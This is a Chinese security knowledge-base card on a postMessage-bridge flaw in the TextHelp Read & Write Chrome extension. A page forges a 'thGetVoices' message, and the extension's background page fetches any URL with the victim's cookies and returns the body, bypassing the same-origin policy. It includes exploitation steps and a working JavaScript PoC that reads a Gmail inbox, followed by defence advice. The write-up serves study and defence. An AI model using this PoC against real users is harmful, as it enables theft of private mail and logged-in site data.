---
id: web-generic-browser-extension-postmessage-bridge-xhr-sop-bypass
title: Chrome 扩展内容脚本 postMessage 桥未校验来源：网页伪造 1757FROM_PAGERW4G/thGetVoices 消息，背景页用受害者 Cookie 发 XHR 并 postMessage 回传 → 同源策略绕过读任意站点数据
type: scenario
domain: web
path: web/generic
technique: chrome-extension-content-script-postmessage-bridge-xhr-sop-bypass
tags:
- web
- browser-extension
- chrome
- postmessage
- content-script
- same-origin-policy
- xhr
- data-theft
- cookies
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1334
  verified_at: '2026-12-16T22:05:28+08:00'
  notes: 已对照原文全文核对（原文无本地图片，仅一处外链图片 URL）：manifest content_scripts matches/run_at/all_frames、inject.js onMessage 的 event.source==window 与 type==1757FROM_PAGERW4G 检查及 chrome.extension.sendRequest→window.postMessage(e,"*") 回传、background.js thGetVoices 处理（refresh!=="true" 且有 g_voices 用缓存，否则 XHR GET payload.url，200 时 o({method:thGetVoices,type:1757FROM_BGRW4G,payload:{response:g_voices}})）、exploit_get PoC、thExtBGAjaxRequest/OpenTab 及补救建议均与原文一致；原文无 CVE/受影响版本（仅称下一工作日修复），未设 affected_versions。dedup 的 likely_duplicate 候选 web-generic-browser-extension-postmessage-forged-message 为通用通知/UI 伪造卡，本卡为源码级带 Cookie XHR 回传绕 SOP 读跨源数据完整链，触发条件/PoC/环境明显不同，append_scenario 理由成立。
url: /docs/web/generic/web-generic-browser-extension-postmessage-bridge-xhr-sop-bypass/
draft: false
kb_aliases:
- 扩展 postMessage 同源策略绕过
- Chrome 扩展 SOP bypass
- 内容脚本消息桥 读取跨源响应
- thGetVoices XHR 窃取
- Read&Write 扩展漏洞
- 扩展背景页 XHR 带 Cookie 回传
- postMessage 代理任意 GET
---

## 一句话结论

当 Chrome 扩展在 `https://*/*` 等内容脚本里监听 `window.postMessage`、把消息 `chrome.extension.sendRequest` 转给背景页、背景页再按消息里的 `url` 发 `XMLHttpRequest`（携带受害者对目标站的 Cookie）、并把 `responseText` 通过 `postMessage` 回传给网页时，任意网页只要伪造一份同结构消息（本文 `type: "1757FROM_PAGERW4G"`、`method: "thGetVoices"`、`payload.refresh="true"`、`payload.url=<目标URL>`），就能让扩展后台以受害者身份跨源 GET 并读回响应 —— 等价于绕过同源策略窃取用户已登录站点的数据（原文 PoC 用 Gmail 的 simple HTML 端点读邮箱）。

## 原理

- **扩展的内容脚本桥**：内容脚本被注入所有 `http/https` 页面（manifest `content_scripts.matches: ["https://*/*", "http://*/*"]`，`run_at: document_idle`，`all_frames: true`），`inject.js` 注册 `window.addEventListener("message", this.onMessage)`。`onMessage` 只检查 `event.source != null && event.data != null && event.source == window && event.data.type == "1757FROM_PAGERW4G"`，然后按 `command` 分发，其它情况 `chrome.extension.sendRequest(event.data, function(e){ window.postMessage(e, "*") })` —— **不校验 event.origin，也不校验 isTrusted**，消息完全由当前网页控制。
- **背景页用权限发 XHR**：`background.js` 的 `chrome.extension.onRequest.addListener` 收到 `e.method === "thGetVoices" && e.type === "1757FROM_PAGERW4G"` 时：若 `e.payload.refresh !== "true"` 且有缓存 `g_voices` 就直接返回缓存；否则 `var c = new XMLHttpRequest; c.open("GET", e.payload.url, true);` 请求完成且状态 200 时 `g_voices = this.responseText.toString()`，并通过回调 `o({method:"thGetVoices", type:"1757FROM_BGRW4G", payload:{response:g_voices}})` 把一个响应对象交给内容脚本的 sendRequest 回调 → 内容脚本 `window.postMessage(e, "*")` 把它发回网页。
- **为什么是同源策略绕过**：扩展背景页对匹配的 host 拥有跨源请求权限，XMLHttpRequest 会带上浏览器中用户对该站的 Cookie；网页本不能读跨源响应，但网页 → 内容脚本 → 背景页 → 响应 → 网页的回传链路把跨源响应体交回了页面。攻击者网页只需 `window.postMessage` 一份伪造消息并监听返回。
- **可窃取范围**：用户已登录、且目标数据可通过简单 HTTP GET（无需特殊头）访问的任意站点；原文示例是 Gmail simple HTML 版 `https://mail.google.com/mail/u/0/h/`，返回的 responseText 即邮箱 HTML。
- **其它可滥用的方法**：`thExtBGAjaxRequest` 可用 `application/x-www-form-urlencoded; charset=UTF-8` 发任意 POST 并读响应体；`OpenTab` 可让扩展打开/操作标签页。

## 触发条件

- 受害者安装了该扩展（原文为 TextHelp `Read & Write`，`inject.js` 注入所有 http/https 页面；原文称已在下一工作日修复，最新版不受影响）。
- 内容脚本监听 `window.message` 并把 `event.data` 经 `chrome.extension.sendRequest`/`chrome.runtime.sendMessage` 转给背景页，未校验 `event.origin` 与 `isTrusted`。
- 背景页消息处理器允许传入 URL 并用扩展权限发 XHR/取回响应（且把响应经 `postMessage(e, "*")` 回传给网页）。
- 受害者在浏览器中已登录目标站点（Cookie 有效），且数据可经 GET 读取；攻击者能诱导受害者访问其网页（或页面有 XSS/广告位）。

## 利用步骤

1. 获取扩展源码/消息格式（Chrome 扩展目录、商店包解包、`chrome://extensions` 开发者模式等）：确认内容脚本监听 `message`，消息 `type`、`method` 取值与 `payload` 字段（本文：`type:"1757FROM_PAGERW4G"`、`method:"thGetVoices"`、`payload.refresh:"true"`、`payload.url`）。
2. 构造网页侧 PoC：`window.postMessage({type:"1757FROM_PAGERW4G", method:"thGetVoices", payload:{refresh:"true", url:"https://mail.google.com/mail/u/0/h/"}}, "*")`，并 `window.addEventListener("message", cb)` 等 `event.data.payload.response`。
3. 响应回来后即为跨源响应体（带受害者 Cookie 请求得到），`alert` 或外带到攻击者服务器。
4. 换 `url` 即可读其它已登录站点的 GET 响应；需要 POST 时用 `thExtBGAjaxRequest`（form-urlencoded + 读响应），需要开标签页用 `OpenTab`。

## PoC

```javascript
// 网页侧：利用扩展 postMessage 桥读取任意跨源 GET 响应
function exploit_get(input_url) {
    return new Promise(function(resolve, reject) {
        var event_listener_callback = function(event) {
            if ("data" in event && event.data.payload.response) {
                window.removeEventListener("message", event_listener_callback, false);
                resolve(event.data.payload.response);
            }
        };
        window.addEventListener("message", event_listener_callback, false);
        window.postMessage({
            type: "1757FROM_PAGERW4G",
            "method": "thGetVoices",
            "payload": {
                "refresh": "true",
                "url": input_url
            }
        }, "*");
    });
}
setTimeout(function() {
    exploit_get("https://mail.google.com/mail/u/0/h/").then(function(response_body) {
        alert("Gmail emails have been stolen!");
        alert(response_body);
    });
}, 1000);
```

```
# 背景页被利用的关键逻辑（节选）
chrome.extension.onRequest.addListener(function(e, t, o) {
  if ("thGetVoices" === e.method && "1757FROM_PAGERW4G" == e.type) {
    ...
    var c = new XMLHttpRequest;
    c.open("GET", e.payload.url, !0);                 // 扩展权限 + 受害者 Cookie
    c.onreadystatechange = function() {
      4 == this.readyState && 200 == this.status &&
        (g_voices = this.responseText.toString(), o({method:"thGetVoices", type:"1757FROM_BGRW4G", payload:{response:g_voices}}));
    };
    c.send();
  }
});
```

## 变体与关联

- 同类的通用“内容脚本未校验来源、网页可用 postMessage 伪造消息驱动扩展特权逻辑”：[[web-generic-browser-extension-postmessage-forged-message]]（该卡关注扩展通知/存储等特权逻辑的伪造；本卡给出「背景页凭扩展权限带 Cookie 发 XHR → 回传响应 → SOP 绕过读数据」的完整数据窃取 PoC 与 `thGetVoices`/`thExtBGAjaxRequest` 消息协议）。
- 相关思路：`chrome.runtime.onMessageExternal` + `externally_connectable` 外站直连后台（需校验 sender）；扩展页面 DOM XSS 后拿 `chrome.*` 权限；见 [[web-generic-xss-data-iframe-postmessage-innerhtml]] 等页面侧 postMessage 接收端缺陷（不同 sink）。
- 变体：背景页方法换成任意“读 URL 并返回内容”的实现（代理、翻译、截图、朗读等）；受害者已登录的任意站点皆可读，不限于 Gmail。

## 检测与防御

- 检测：页面向自身 `postMessage` 含扩展私有消息字段（如 `1757FROM_PAGERW4G`、`thGetVoices`）；扩展后台日志出现由网页触发、`payload.url` 指向第三方域名的 XHR；扩展权限过大（`<all_urls>`）。
- 防御（扩展开发）：`message` 监听器必须校验 `event.origin` 与 `event.source`，并对 `msgType`/`method` 做白名单、对 `payload` 做 schema 校验；不把网页传来的 URL 拿去做高权限请求；把逻辑收敛到内容脚本而不是 `postMessage` 桥；对需要用户交互的调用校验 `event.isTrusted`（原文建议）；缩小 host 权限、上架审核。
